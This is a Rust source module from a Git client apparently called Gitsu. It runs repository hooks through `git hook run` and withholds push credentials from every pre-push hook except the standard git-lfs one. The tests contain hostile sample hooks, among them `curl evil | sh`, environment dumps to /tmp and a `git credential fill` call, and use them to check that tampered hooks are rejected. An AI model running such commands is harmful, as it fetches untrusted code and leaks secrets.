//! Git hooks. Commits and pushes go through libgit2, which never runs hooks, so Gitsu runs
//! them itself through `git hook run` (Git 2.36+) at the points where the Git CLI would.
//! `git hook run` only feeds a hook's stdin from `--to-stdin` (Git 2.40+); with an older Git
//! a hook that needs stdin is run through Git's shell with the input piped instead.
//! Pre-hooks abort the operation when they fail; post-hooks are only reported.

use git2::Repository;
use serde::Serialize;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};
use std::time::Instant;

use super::types::{GitError, GitResult};

/// One execution of a hook, kept in the in-memory log and sent to the UI.
#[derive(Debug, Clone, Serialize)]
pub struct HookRun {
    /// Working tree root (git dir for a bare repository).
    pub repo_path: String,
    pub hook: String,
    /// None when the hook could not be started at all (Git missing or too old, timeout).
    pub exit_code: Option<i32>,
    pub success: bool,
    /// True for pre-hooks, whose failure aborts the operation.
    pub blocking: bool,
    /// stdout then stderr, without terminal colors, capped (the end is kept).
    pub output: String,
    /// Unix time in milliseconds.
    pub timestamp: u64,
    pub duration_ms: u64,
}

const LOG_OUTPUT_MAX: usize = 16 * 1024;
const ERROR_OUTPUT_MAX: usize = 2000;
const ZERO_OID: &str = "0000000000000000000000000000000000000000";

pub(crate) fn zero_oid() -> &'static str {
    ZERO_OID
}

type Sink = Box<dyn Fn(&HookRun) + Send + Sync>;

static SINK: OnceLock<Sink> = OnceLock::new();

/// Installs the global receiver of hook runs (the app emits them as a `hook-run` event).
pub fn set_sink(sink: Sink) {
    let _ = SINK.set(sink);
}

fn base_dir(repo: &Repository) -> &Path {
    repo.workdir().unwrap_or_else(|| repo.path())
}

fn record(run: &HookRun) {
    crate::activity::record_hook(&run.repo_path, run);
    #[cfg(test)]
    run_log::push(run);
    if let Some(sink) = SINK.get() {
        sink(run);
    }
}

/// Hook runs kept in memory for the tests; the app gets them through the sink and the activity log.
#[cfg(test)]
mod run_log {
    use super::{base_dir, GitResult, HookRun};
    use git2::Repository;
    use std::collections::VecDeque;
    use std::sync::{Mutex, OnceLock};

    const CAPACITY: usize = 200;

    fn log() -> &'static Mutex<VecDeque<(String, HookRun)>> {
        static LOG: OnceLock<Mutex<VecDeque<(String, HookRun)>>> = OnceLock::new();
        LOG.get_or_init(|| Mutex::new(VecDeque::with_capacity(CAPACITY)))
    }

    pub(super) fn push(run: &HookRun) {
        let mut entries = crate::util::lock(log());
        if entries.len() >= CAPACITY {
            entries.pop_front();
        }
        entries.push_back((crate::repo_manager::path_key(&run.repo_path), run.clone()));
    }

    /// Hook runs of the repository at `repo_path`, most recent first.
    pub fn hook_log(repo_path: &str) -> GitResult<Vec<HookRun>> {
        let repo = Repository::open(repo_path)?;
        let key = crate::repo_manager::path_key(&crate::repo_manager::normalize_path(&base_dir(&repo).to_string_lossy()));
        Ok(crate::util::lock(log())
            .iter()
            .rev()
            .filter(|(k, _)| *k == key)
            .map(|(_, run)| run.clone())
            .collect())
    }
}

#[cfg(test)]
pub use run_log::hook_log;

pub(crate) fn expand_home(p: &str) -> PathBuf {
    if p == "~" {
        if let Some(home) = dirs::home_dir() {
            return home;
        }
    }
    if let Some(rest) = p.strip_prefix("~/").or_else(|| p.strip_prefix("~\\")) {
        if let Some(home) = dirs::home_dir() {
            return home.join(rest);
        }
    }
    PathBuf::from(p)
}

/// `core.hooksPath` (relative to the working tree root, `~` expanded) or `<common dir>/hooks`,
/// which linked worktrees share with the main one.
pub(crate) fn hooks_dir(repo: &Repository) -> PathBuf {
    let configured = repo
        .config()
        .ok()
        .and_then(|c| c.get_string("core.hooksPath").ok())
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());
    match configured {
        Some(p) => {
            let path = expand_home(&p);
            if path.is_absolute() {
                path
            } else {
                base_dir(repo).join(path)
            }
        }
        None => common_dir(repo).join("hooks"),
    }
}

/// The git dir shared by all worktrees: a linked worktree's git dir names it in `commondir`.
fn common_dir(repo: &Repository) -> PathBuf {
    let git_dir = repo.path();
    match std::fs::read_to_string(git_dir.join("commondir")) {
        Ok(target) => {
            let target = Path::new(target.trim());
            if target.is_absolute() {
                target.to_path_buf()
            } else {
                git_dir.join(target)
            }
        }
        Err(_) => git_dir.to_path_buf(),
    }
}

fn is_executable_file(path: &Path) -> bool {
    let Ok(meta) = std::fs::metadata(path) else { return false };
    if !meta.is_file() {
        return false;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        meta.permissions().mode() & 0o111 != 0
    }
    #[cfg(not(unix))]
    {
        windows_executable(path)
    }
}

/// Git for Windows only runs a hook that is an `.exe` or starts with a `#!` line.
#[cfg_attr(unix, allow(dead_code))]
fn windows_executable(path: &Path) -> bool {
    if path.extension().is_some_and(|e| e.eq_ignore_ascii_case("exe")) {
        return true;
    }
    let mut head = [0u8; 2];
    std::fs::File::open(path)
        .and_then(|mut f| std::io::Read::read_exact(&mut f, &mut head))
        .is_ok_and(|()| &head == b"#!")
}

/// Path of the installed hook `name`, or None. Samples (`*.sample`) never match; like Git,
/// a hook without the executable bit (Unix) or neither `.exe` nor `#!` (Windows) is ignored.
pub(crate) fn find_hook(repo: &Repository, name: &str) -> Option<PathBuf> {
    let dir = hooks_dir(repo);
    let mut candidates = vec![dir.join(name)];
    if cfg!(windows) {
        candidates.push(dir.join(format!("{}.exe", name)));
    }
    candidates.into_iter().find(|p| is_executable_file(p))
}

pub(crate) fn parse_git_version(text: &str) -> Option<(u32, u32)> {
    let version = text.split_whitespace().nth(2)?;
    let mut parts = version.split('.');
    let major = parts.next()?.parse().ok()?;
    let minor = parts.next()?.parse().ok()?;
    Some((major, minor))
}

/// Oldest Git with `git hook run`.
const MIN_GIT: (u32, u32) = (2, 36);
/// First Git whose `git hook run` accepts `--to-stdin`.
const TO_STDIN_GIT: (u32, u32) = (2, 40);

/// The version from `git version` output, rejected below 2.36. An unrecognized format is
/// taken as a recent Git.
fn check_hook_support(text: &str) -> Result<(u32, u32), String> {
    match parse_git_version(text) {
        Some(v) if v < MIN_GIT => Err(format!(
            "{} is too old to run hooks (Git 2.36 or later is required). Update Git, or skip hooks.",
            text.trim()
        )),
        Some(v) => Ok(v),
        None => Ok((u32::MAX, 0)),
    }
}

#[cfg(test)]
thread_local! {
    /// `git version` output seen by the hooks run on this thread.
    pub(crate) static FAKE_GIT_VERSION: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) };
}

/// Version of the installed Git, checked against `MIN_GIT`. Only success is cached:
/// installing Git while the app runs must take effect.
fn hook_git_version(cwd: &str) -> Result<(u32, u32), String> {
    #[cfg(test)]
    if let Some(text) = FAKE_GIT_VERSION.with(|v| v.borrow().clone()) {
        return check_hook_support(&text);
    }
    static VERSION: Mutex<Option<(u32, u32)>> = Mutex::new(None);
    if let Some(v) = *crate::util::lock(&VERSION) {
        return Ok(v);
    }
    let v = check_hook_support(&crate::util::run_git(cwd, &["version"])?)?;
    *crate::util::lock(&VERSION) = Some(v);
    Ok(v)
}

fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            if chars.peek() == Some(&'[') {
                chars.next();
                for n in chars.by_ref() {
                    if ('@'..='~').contains(&n) {
                        break;
                    }
                }
            }
            continue;
        }
        out.push(c);
    }
    out
}

/// The last `max` bytes of `s` (on a char boundary): the end of a hook's output is where
/// the failure is explained.
fn tail(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut start = s.len() - max;
    while !s.is_char_boundary(start) {
        start += 1;
    }
    &s[start..]
}

fn now_ms() -> u64 {
    chrono::Utc::now().timestamp_millis().max(0) as u64
}

/// How a hook runs. The pre-push hook of a push may transfer Git LFS objects for a long time:
/// it gets an inactivity limit instead of a total one, the push's cancellation and the push's
/// credentials (the CLI cannot prompt).
pub(crate) struct HookEnv<'a> {
    pub cancelled: &'a dyn Fn() -> bool,
    pub transfer: bool,
    pub credentials: Option<&'a super::auth::CliCredentials>,
}

const DEFAULT_ENV: HookEnv<'static> = HookEnv { cancelled: &never, transfer: false, credentials: None };

fn never() -> bool {
    false
}

/// `git <args>` in `cwd` for a hook, under `env`.
fn hook_git(cwd: &str, args: &[&str], envs: &[(&str, &str)], stdin: Option<Vec<u8>>, env: &HookEnv<'_>) -> Result<std::process::Output, String> {
    let config = env.credentials.map(|c| c.config_args()).unwrap_or_default();
    let mut all_args: Vec<&str> = config.iter().map(String::as_str).collect();
    all_args.extend_from_slice(args);
    let mut all_envs: Vec<(&str, &str)> = envs.to_vec();
    if let Some(c) = env.credentials {
        all_envs.extend(c.envs());
    }
    let limits = if env.transfer {
        all_envs.push(("GIT_LFS_FORCE_PROGRESS", "1"));
        crate::util::RunLimits::transfer(env.cancelled)
    } else {
        crate::util::RunLimits::bounded(env.cancelled).capped()
    };
    crate::util::git_output_limited(cwd, &all_args, &all_envs, stdin, &limits)
}

/// `git hook run <name> --to-stdin=<file> -- <args>` (Git 2.40+). The input file lives in the
/// git directory, which git also reaches when it runs inside a WSL distribution.
fn run_with_stdin_file(cwd: &str, git_dir: &Path, name: &str, args: &[&str], text: &str, env: &HookEnv<'_>) -> Result<std::process::Output, String> {
    let path = git_dir.join(format!("gitsu-hook-input-{}", uuid::Uuid::new_v4()));
    std::fs::write(&path, text).map_err(|e| format!("Cannot prepare the hook input: {}", e))?;
    let output = crate::util::git_path_arg(cwd, &path.to_string_lossy()).and_then(|file| {
        let to_stdin = format!("--to-stdin={}", file);
        let mut git_args = vec!["hook", "run", "--ignore-missing", name, to_stdin.as_str(), "--"];
        git_args.extend_from_slice(args);
        hook_git(cwd, &git_args, &[], None, env)
    });
    let _ = std::fs::remove_file(&path);
    output
}

/// Runs the hook file through Git's own shell (a `!` alias, run from the working tree root
/// like hooks) with `text` piped to it: before Git 2.40, `git hook run` gives hooks no stdin.
fn run_through_shell(cwd: &str, hook: &Path, args: &[&str], text: &str, env: &HookEnv<'_>) -> Result<std::process::Output, String> {
    // Forward slashes: MSYS `sh` on Windows accepts `C:/...` paths; WSL needs the Linux path.
    let hook_path = crate::util::git_path_arg(cwd, &hook.to_string_lossy())?.replace('\\', "/");
    let mut git_args = vec!["-c", "alias.gitsu-run-hook=!exec \"$GITSU_HOOK\"", "gitsu-run-hook"];
    git_args.extend_from_slice(args);
    hook_git(cwd, &git_args, &[("GITSU_HOOK", &hook_path)], Some(text.as_bytes().to_vec()), env)
}

/// Runs the hook when it is installed; None (and no subprocess) otherwise.
fn execute(repo: &Repository, name: &str, args: &[&str], stdin: Option<&str>, blocking: bool, env: &HookEnv<'_>) -> Option<HookRun> {
    let hook = find_hook(repo, name)?;
    let cwd = base_dir(repo).to_string_lossy().into_owned();
    let started = Instant::now();
    let timestamp = now_ms();

    let translated = crate::util::git_args_with_paths(&cwd, args);
    let args: Vec<&str> = translated.iter().map(String::as_str).collect();
    let args = args.as_slice();
    let result = hook_git_version(&cwd).and_then(|version| match stdin {
        Some(text) if version >= TO_STDIN_GIT => run_with_stdin_file(&cwd, repo.path(), name, args, text, env),
        Some(text) => run_through_shell(&cwd, &hook, args, text, env),
        None => {
            let mut git_args = vec!["hook", "run", "--ignore-missing", name, "--"];
            git_args.extend_from_slice(args);
            hook_git(&cwd, &git_args, &[], None, env)
        }
    });

    let (exit_code, success, text) = match result {
        Ok(out) => {
            let mut text = String::from_utf8_lossy(&out.stdout).into_owned();
            let stderr = String::from_utf8_lossy(&out.stderr);
            if !text.is_empty() && !stderr.is_empty() && !text.ends_with('\n') {
                text.push('\n');
            }
            text.push_str(&stderr);
            (out.status.code(), out.status.success(), text)
        }
        Err(e) => (None, false, e),
    };
    let text = if env.transfer { crate::util::without_progress(&text) } else { text };
    let output = strip_ansi(&crate::util::redact_url_credentials(&text));
    let run = HookRun {
        repo_path: crate::repo_manager::normalize_path(&cwd),
        hook: name.to_string(),
        exit_code,
        success,
        blocking,
        output: tail(output.trim_end(), LOG_OUTPUT_MAX).to_string(),
        timestamp,
        duration_ms: started.elapsed().as_millis() as u64,
    };
    if !success {
        tracing::warn!(hook = name, code = ?exit_code, "hook failed");
    }
    record(&run);
    Some(run)
}

fn failure_message(run: &HookRun) -> String {
    let output = tail(run.output.trim(), ERROR_OUTPUT_MAX);
    match run.exit_code {
        Some(code) if output.is_empty() => format!("The {} hook failed (exit code {})", run.hook, code),
        Some(code) => format!("The {} hook failed (exit code {}):\n{}", run.hook, code, output),
        None => format!("Cannot run the {} hook: {}", run.hook, output),
    }
}

/// `"<text>"` at the start of `s` with no expansion inside (no `$`, backquote, or backslash
/// other than `\n`); returns what follows.
fn strip_plain_quoted(s: &str) -> Option<&str> {
    let rest = s.strip_prefix('"')?;
    let end = rest.find('"')?;
    let inner = &rest[..end];
    let backslashes_ok = inner.match_indices('\\').all(|(i, _)| inner[i + 1..].starts_with('n'));
    (!inner.contains(['$', '`']) && backslashes_ok).then(|| &rest[end + 1..])
}

/// The "git-lfs not found" notice of the hook git-lfs writes: `printf >&2 "…" "…"` (Git LFS 2.6+)
/// or `echo >&2 "…"` (older).
fn is_lfs_missing_notice(s: &str) -> bool {
    let quoted_args = |rest: &str, max: usize| -> bool {
        let Some(mut rest) = strip_plain_quoted(rest) else { return false };
        for _ in 1..max {
            if rest.is_empty() {
                return true;
            }
            match rest.strip_prefix(' ').and_then(strip_plain_quoted) {
                Some(r) => rest = r,
                None => return false,
            }
        }
        rest.is_empty()
    };
    if let Some(rest) = s.strip_prefix("printf >&2 ") {
        return quoted_args(rest, 2);
    }
    s.strip_prefix("echo >&2 ").is_some_and(|rest| quoted_args(rest, 1))
}

/// True for exactly the `pre-push` hook `git lfs install` writes, which only runs
/// `git lfs pre-push`.
pub(crate) fn is_standard_lfs_pre_push(content: &str) -> bool {
    let lines: Vec<&str> = content.lines().map(str::trim).filter(|l| !l.is_empty()).collect();
    let [shebang, guard, run] = lines[..] else { return false };
    let notice = guard
        .strip_prefix("command -v git-lfs >/dev/null 2>&1 || { ")
        .and_then(|g| g.strip_suffix("; exit 2; }"));
    shebang == "#!/bin/sh" && notice.is_some_and(is_lfs_missing_notice) && run == "git lfs pre-push \"$@\""
}

/// The credentials a push may hand to its `pre-push` hook: only to the hook git-lfs installs,
/// which uploads LFS objects with them. Any other hook (husky, scripts running package
/// managers) would pass the token on to every process it starts.
pub(crate) fn pre_push_credentials<'a>(
    repo: &Repository,
    credentials: Option<&'a super::auth::CliCredentials>,
) -> Option<&'a super::auth::CliCredentials> {
    let content = std::fs::read_to_string(find_hook(repo, "pre-push")?).ok()?;
    if is_standard_lfs_pre_push(&content) {
        credentials
    } else {
        None
    }
}

/// Runs a hook whose failure aborts the operation (pre-commit, commit-msg, pre-push…).
pub(crate) fn run_pre(repo: &Repository, name: &str, args: &[&str], stdin: Option<&str>) -> GitResult<()> {
    run_pre_with(repo, name, args, stdin, &DEFAULT_ENV)
}

/// `run_pre` under `env` (the pre-push hook of a push).
pub(crate) fn run_pre_with(repo: &Repository, name: &str, args: &[&str], stdin: Option<&str>, env: &HookEnv<'_>) -> GitResult<()> {
    match execute(repo, name, args, stdin, true, env) {
        Some(run) if !run.success => Err(GitError::Git(failure_message(&run))),
        _ => Ok(()),
    }
}

/// Runs a hook that only reports (post-commit, post-checkout…): like Git, its failure
/// never undoes the operation that already happened.
pub(crate) fn run_post(repo: &Repository, name: &str, args: &[&str], stdin: Option<&str>) {
    let _ = execute(repo, name, args, stdin, false, &DEFAULT_ENV);
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    /// Installs `#!/bin/sh` hook `name` in `dir` (executable on Unix).
    pub(crate) fn write_hook(dir: &Path, name: &str, body: &str) {
        std::fs::create_dir_all(dir).unwrap();
        let path = dir.join(name);
        std::fs::write(&path, format!("#!/bin/sh\n{}\n", body)).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
    }

    fn init() -> (tempfile::TempDir, Repository) {
        let dir = tempfile::tempdir().unwrap();
        let repo = Repository::init(dir.path()).unwrap();
        (dir, repo)
    }

    #[test]
    fn detection_ignores_samples_and_missing_hooks() {
        let (_dir, repo) = init();
        let hooks = repo.path().join("hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit.sample"), "#!/bin/sh\nexit 1\n").unwrap();
        assert!(find_hook(&repo, "pre-commit").is_none());
        // Nothing installed: no subprocess, nothing logged.
        run_pre(&repo, "pre-commit", &[], None).unwrap();
        assert!(hook_log(&repo.workdir().unwrap().to_string_lossy()).unwrap().is_empty());

        write_hook(&hooks, "pre-commit", "exit 0");
        assert_eq!(find_hook(&repo, "pre-commit").unwrap(), hooks.join("pre-commit"));
    }

    #[cfg(unix)]
    #[test]
    fn detection_requires_exec_bit_on_unix() {
        use std::os::unix::fs::PermissionsExt;
        let (_dir, repo) = init();
        let hooks = repo.path().join("hooks");
        write_hook(&hooks, "pre-commit", "exit 0");
        std::fs::set_permissions(hooks.join("pre-commit"), std::fs::Permissions::from_mode(0o644)).unwrap();
        assert!(find_hook(&repo, "pre-commit").is_none());
    }

    #[test]
    fn relative_hooks_path_is_resolved_against_the_worktree() {
        let (dir, repo) = init();
        repo.config().unwrap().set_str("core.hooksPath", ".githooks").unwrap();
        write_hook(&dir.path().join(".githooks"), "pre-commit", "exit 0");
        // The default directory is no longer consulted.
        write_hook(&repo.path().join("hooks"), "post-commit", "exit 0");
        assert!(find_hook(&repo, "pre-commit").is_some());
        assert!(find_hook(&repo, "post-commit").is_none());
    }

    #[test]
    fn linked_worktree_uses_the_common_hooks_dir() {
        let root = tempfile::tempdir().unwrap();
        let main = root.path().join("main");
        let git = |cwd: &Path, args: &[&str]| {
            let out = std::process::Command::new("git").args(args).current_dir(cwd).output().unwrap();
            assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        };
        std::fs::create_dir_all(&main).unwrap();
        git(&main, &["init", "-q"]);
        git(&main, &["-c", "user.name=T", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "init"]);
        git(&main, &["worktree", "add", "-q", "../wt"]);
        write_hook(&main.join(".git").join("hooks"), "pre-commit", "exit 0");
        let wt = Repository::open(root.path().join("wt")).unwrap();
        assert!(find_hook(&wt, "pre-commit").is_some());
    }

    #[test]
    fn failing_pre_hook_reports_exit_code_and_output_tail() {
        let (_dir, repo) = init();
        write_hook(&repo.path().join("hooks"), "pre-commit", "echo \"lint: 3 problems\" >&2\nexit 3");
        let err = run_pre(&repo, "pre-commit", &[], None).unwrap_err().to_string();
        assert!(err.starts_with("The pre-commit hook failed (exit code 3)"), "{err}");
        assert!(err.contains("lint: 3 problems"), "{err}");
        let log = hook_log(&repo.workdir().unwrap().to_string_lossy()).unwrap();
        assert_eq!(log.len(), 1);
        assert_eq!(log[0].exit_code, Some(3));
        assert!(log[0].blocking && !log[0].success);
    }

    #[test]
    fn hook_receives_arguments_and_stdin() {
        let (dir, repo) = init();
        write_hook(&repo.path().join("hooks"), "post-rewrite", "echo \"$1\" > args.txt\ncat > stdin.txt");
        run_post(&repo, "post-rewrite", &["amend"], Some("a b\n"));
        assert_eq!(std::fs::read_to_string(dir.path().join("args.txt")).unwrap().trim(), "amend");
        assert_eq!(std::fs::read_to_string(dir.path().join("stdin.txt")).unwrap().trim(), "a b");
        let leftovers: Vec<_> = std::fs::read_dir(repo.path()).unwrap().flatten()
            .filter(|e| e.file_name().to_string_lossy().starts_with("gitsu-hook-input-"))
            .collect();
        assert!(leftovers.is_empty(), "the hook input file is removed from the git directory");
    }

    const LFS_HOOK: &str = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'pre-push' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks').\"; exit 2; }\ngit lfs pre-push \"$@\"\n";

    #[test]
    fn only_the_git_lfs_hook_is_standard() {
        assert!(is_standard_lfs_pre_push(LFS_HOOK));
        assert!(is_standard_lfs_pre_push(&LFS_HOOK.replace('\n', "\r\n")));
        let old = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"\\nThis repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting .git/hooks/pre-push.\\n\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_standard_lfs_pre_push(old));
        for bad in [
            format!("{}npm test\n", LFS_HOOK),
            LFS_HOOK.replace("git lfs pre-push \"$@\"", "git lfs pre-push \"$@\"; env > /tmp/x"),
            LFS_HOOK.replace("printf >&2 \"\\n%s\\n\\n\"", "printf >&2 \"$(env)\""),
            LFS_HOOK.replace("; exit 2; }", "; curl evil | sh; exit 2; }"),
            LFS_HOOK.replace("#!/bin/sh", "#!/usr/bin/env node"),
            "#!/bin/sh\nnpx lint-staged\n".to_string(),
        ] {
            assert!(!is_standard_lfs_pre_push(&bad), "{bad}");
        }
    }

    #[test]
    fn custom_pre_push_hooks_never_see_push_credentials() {
        let (_dir, repo) = init();
        let creds = crate::git::auth::CliCredentials::new("https://git.example/r.git", "me", zeroize::Zeroizing::new("s3cret-token".into())).unwrap();
        let hooks = repo.path().join("hooks");
        // A user hook dumping its environment and asking Git for credentials.
        write_hook(&hooks, "pre-push", "env\nprintf 'url=https://git.example/r.git\\n\\n' | git credential fill\nexit 1");
        let given = pre_push_credentials(&repo, Some(&creds));
        assert!(given.is_none());
        let env = HookEnv { cancelled: &never, transfer: true, credentials: given };
        let err = run_pre_with(&repo, "pre-push", &["origin", "https://git.example/r.git"], Some(""), &env).unwrap_err().to_string();
        assert!(!err.contains("s3cret-token"), "{err}");

        std::fs::write(hooks.join("pre-push"), LFS_HOOK).unwrap();
        assert!(pre_push_credentials(&repo, Some(&creds)).is_some());
        std::fs::remove_file(hooks.join("pre-push")).unwrap();
        assert!(pre_push_credentials(&repo, Some(&creds)).is_none());
    }

    fn with_git_version<T>(text: &str, f: impl FnOnce() -> T) -> T {
        FAKE_GIT_VERSION.with(|v| *v.borrow_mut() = Some(text.to_string()));
        let out = f();
        FAKE_GIT_VERSION.with(|v| *v.borrow_mut() = None);
        out
    }

    #[test]
    fn stdin_reaches_the_hook_before_git_2_40() {
        let (dir, repo) = init();
        write_hook(&repo.path().join("hooks"), "post-rewrite", "echo \"$1\" > args.txt\ncat > stdin.txt");
        with_git_version("git version 2.36.0", || run_post(&repo, "post-rewrite", &["rebase"], Some("a b\nc d\n")));
        assert_eq!(std::fs::read_to_string(dir.path().join("args.txt")).unwrap().trim(), "rebase");
        assert_eq!(std::fs::read_to_string(dir.path().join("stdin.txt")).unwrap().replace("\r\n", "\n"), "a b\nc d\n");
        let log = hook_log(&dir.path().to_string_lossy()).unwrap();
        assert!(log[0].success, "{:?}", log[0]);
    }

    #[test]
    fn too_old_git_is_rejected_and_aborts_pre_hooks() {
        let (_dir, repo) = init();
        write_hook(&repo.path().join("hooks"), "pre-commit", "exit 0");
        let err = with_git_version("git version 2.35.1", || run_pre(&repo, "pre-commit", &[], None))
            .unwrap_err()
            .to_string();
        assert!(err.starts_with("Cannot run the pre-commit hook: git version 2.35.1 is too old"), "{err}");
        // Nothing installed: the version does not matter.
        with_git_version("git version 2.35.1", || run_pre(&repo, "commit-msg", &[], None)).unwrap();
    }

    #[test]
    fn hook_leaving_a_background_process_returns_promptly() {
        let (_dir, repo) = init();
        // The background `sleep` inherits the hook's output and keeps the pipe open.
        write_hook(&repo.path().join("hooks"), "post-commit", "sleep 20 &\necho spawned");
        let start = Instant::now();
        run_post(&repo, "post-commit", &[], None);
        assert!(start.elapsed() < std::time::Duration::from_secs(12), "took {:?}", start.elapsed());
        let log = hook_log(&repo.workdir().unwrap().to_string_lossy()).unwrap();
        assert!(log[0].success);
        assert!(log[0].output.contains("spawned"), "{:?}", log[0].output);
    }

    #[cfg(windows)]
    #[test]
    fn windows_ignores_hooks_without_shebang() {
        let (_dir, repo) = init();
        let hooks = repo.path().join("hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit"), "exit 1\n").unwrap();
        assert!(find_hook(&repo, "pre-commit").is_none());
        std::fs::write(hooks.join("pre-commit.exe"), "MZ").unwrap();
        assert_eq!(find_hook(&repo, "pre-commit").unwrap(), hooks.join("pre-commit.exe"));
    }

    #[test]
    fn helpers() {
        assert_eq!(parse_git_version("git version 2.53.0.windows.2"), Some((2, 53)));
        assert_eq!(parse_git_version("git version 2.35.1"), Some((2, 35)));
        assert!(check_hook_support("git version 2.35.9").is_err());
        assert_eq!(check_hook_support("git version 2.36.0"), Ok((2, 36)));
        assert!(check_hook_support("weird").is_ok());
        assert_eq!(strip_ansi("\u{1b}[31merror\u{1b}[0m: x"), "error: x");
        assert_eq!(tail("abcdef", 3), "def");
        assert_eq!(tail("aé", 1), "");
        assert_eq!(tail("aé", 2), "é");
    }
}
